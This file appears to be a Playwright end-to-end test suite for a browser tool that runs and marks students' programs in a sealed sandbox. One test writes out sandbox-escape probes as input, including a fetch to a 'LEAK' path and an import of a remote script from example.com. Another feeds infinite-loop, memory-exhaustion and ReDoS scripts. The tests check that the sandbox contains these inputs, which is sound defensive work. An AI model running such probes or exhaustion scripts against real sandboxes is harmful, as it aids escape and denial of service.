import { expect, type Page, test } from "@playwright/test";
import { strToU8, zipSync } from "fflate";
import type { Submission } from "../src/engine/types";
import type { TestResults, TestSettings } from "../src/tester/types";
import { problems } from "./contrast";

test.setTimeout(240_000);
test.use({ actionTimeout: 15_000 });

const run = (page: Page, code: string, tests = [""], seconds = 5, path = "main.js") => page.evaluate(async ([file, text, inputs, limit]) => {
  const results = await window.testClass([{ name: "s", files: [{ path: file, text }], submittedAt: null }] as Submission[],
    { kind: "program", tests: inputs.map((input) => ({ input, expected: null })), tolerance: null, numbersOnly: false, seconds: limit, main: {} } as TestSettings);
  return results.students[0].cases.map(({ passed: _, message: __, ...c }) => c);
}, [path, code, tests, seconds] as const);

test("JavaScript and TypeScript run in the sealed area", async ({ page }) => {
  await page.goto("/parity.html");
  expect(await run(page, `const n = Number(prompt("n?"));\nconsole.log([n * 2]);`, ["5\n", ""])).toEqual([
    { status: "ok", output: "[ 10 ]\n", detail: "", path: null, line: null }, { status: "more_input", output: "", detail: "", path: null, line: null }]);
  expect(await run(page, `enum A { X = 3 }\nconst n: number = A.X;\nconsole.log(n);\nnull!.x;`, [""], 5, "main.ts")).toEqual([
    { status: "error", output: "3\n", detail: "TypeError: cannot read property 'x' of null", path: "main.ts", line: 4 }]);
});

test("hostile scripts reach nothing, and only lie about themselves", async ({ page }) => {
  const asked: string[] = [];
  page.context().on("request", (r) => asked.push(r.url()));
  await page.goto("/parity.html");
  await page.evaluate(() => localStorage.setItem("secret", "kept"));
  const root = `const all = [globalThis, this, Function("return this")(), (0, eval)("this"), console.log.constructor("return globalThis")()];`;
  const [found] = await run(page, `${root}\nconst names = ["fetch", "XMLHttpRequest", "WebSocket", "EventSource", "importScripts", "postMessage", "indexedDB", "localStorage", "caches", "Worker", "navigator", "self", "parent", "WebAssembly"];
for (const g of all) for (const n of names) if (g && g[n] !== undefined) console.log(n);
try { fetch("/LEAK"); } catch {} try { import("https://example.com/LEAK.js").catch(() => {}); } catch {} try { new Function("postMessage('x')")(); } catch {}`);
  expect([found.status, found.output]).toEqual(["ok", ""]);
  expect(asked.filter((a) => a.includes("LEAK"))).toEqual([]);
  expect(await page.evaluate(() => localStorage.getItem("secret"))).toBe("kept");
});

test("endless, greedy and deep scripts are stopped, and the next one runs", async ({ page }) => {
  await page.goto("/parity.html");
  await run(page, "console.log(1)");
  for (const [code, status] of [["for (;;);", "timeout"], ["for (;;) { try { for (;;); } catch {} finally { continue; } }", "timeout"], ["(function f() { Promise.resolve().then(f); })();", "timeout"], ["setInterval(() => {}, 1);", "timeout"],
    ["for (;;) console.log('x'.repeat(999));", "output_limit"], ["const a = []; for (;;) a.push(new Array(1e5).fill(1.5));", "memory timeout"] /* filling takes a while on a busy computer */, ["const f = () => f() + 1; f();", "error"], ["let s = 'x'; for (;;) s += s;", "error memory timeout"], ["JSON.parse('['.repeat(1e6));", "error"], ["/(a+)+b/.test('a'.repeat(40));", "timeout error"]]) {
    const started = Date.now();
    const cases = await run(page, code, ["", ""], 3);
    expect(status, `${code}: ${cases[0].status} ${cases[0].detail}`).toContain(cases[0].status);
    expect(Date.now() - started, code).toBeLessThan(12_000);
    expect((await run(page, "console.log(1)"))[0].output).toBe("1\n");
  }
});

test("a class of several languages: one set of tests, a shared rare answer, and marks", async ({ page, baseURL }) => {
  const sent: string[] = [];
  page.context().on("request", (r) => sent.push(`${r.method()} ${r.url()} ${r.postData() ?? ""}`));
  const good = ["n = int(input())\nprint(sum(range(n + 1)))\n", "total = 0\nfor i in range(int(input()) + 1):\n    total += i\nprint(total)\n", "n = int(input())\nprint(n * (n + 1) // 2)\n"];
  const files: Record<string, string> = Object.fromEntries(Array.from({ length: 7 }, (_, i) => [`good${i}/main.py`, `${good[i % 3]}# ${i}\n`]));
  files["asha/sum.js"] = `const n = Number(require("fs").readFileSync(0, "utf8"));\nlet total = 0;\nfor (let i = 0; i < n; i++) total += i;\nconsole.log(total);\n`;
  files["bilal/main.py"] = `n = int(input())\nt = 0\nfor i in range(n):\n    t = t + i\nprint(float(t))\n`;
  files["chitra/app.ts"] = `import express from "express";\nconst app = express();\n`;
  files["dev/Main.java"] = `public class Main { public static void main(String[] a) { System.out.println(1); } }\n`;
  await page.goto("/#/tools/batch");
  await page.getByLabel("Choose files").setInputFiles({ name: "Mixed.zip", mimeType: "application/zip", buffer: Buffer.from(zipSync(Object.fromEntries(Object.entries(files).map(([p, t]) => [p, strToU8(t)])))) });
  await page.getByRole("button", { name: "Compare 11 submissions" }).click();
  await page.getByRole("tab", { name: "Tests" }).click({ timeout: 90_000 });
  await expect(page.getByText(/This class uses several languages/)).toBeVisible();
  await page.getByRole("button", { name: "Add a test" }).click();
  await page.getByLabel("Input of test 1").fill("4");
  await page.getByLabel("Expected answer of test 1").fill("10");
  await page.getByRole("button", { name: "Run tests" }).click();
  await expect(page.getByText("10 run · 1 not run")).toBeVisible({ timeout: 120_000 });
  await expect(page.getByRole("row", { name: /^asha/ })).toContainText("JavaScript");
  await expect(page.getByRole("row", { name: /^asha/ })).toContainText("wrong");
  await expect(page.getByRole("row", { name: /^chitra/ })).toContainText("Can't be run here: it uses express");
  await expect(page.getByText("Java, so it was not run")).toBeVisible();
  await expect(page.locator(".shared")).toContainText(/asha and bilal|bilal and asha/);
  expect(await problems(page)).toEqual([]);
  await page.getByRole("tab", { name: "Marks" }).click();
  await page.getByRole("button", { name: "From your tests" }).click();
  await page.getByRole("button", { name: "Whole class" }).click();
  await expect(page.getByRole("row", { name: /^asha/ })).toContainText("0");
  await expect(page.getByRole("row", { name: /^chitra/ })).toContainText("no value"); // not a 0
  expect(sent.filter((s) => !s.startsWith(`GET ${baseURL}/`) && !s.startsWith(`GET blob:${baseURL}/`) && !s.startsWith("GET data:text/javascript"))).toEqual([]);
});

test("two programs in two languages are run on the same inputs", async ({ page }) => {
  await page.goto("/parity.html");
  const results = await page.evaluate(() => window.testClass([
    { name: "a", files: [{ path: "a.py", text: "print(int(input()) ** 2)" }], submittedAt: null }, { name: "b", files: [{ path: "b.js", text: "console.log(prompt() ** 2)" }], submittedAt: null }],
    { kind: "program", tests: [{ input: "3\n", expected: "9" }], tolerance: null, numbersOnly: false, seconds: 5, main: {} })) as TestResults;
  expect(results.students.map((s) => s.passed)).toEqual([1, 1]);
});
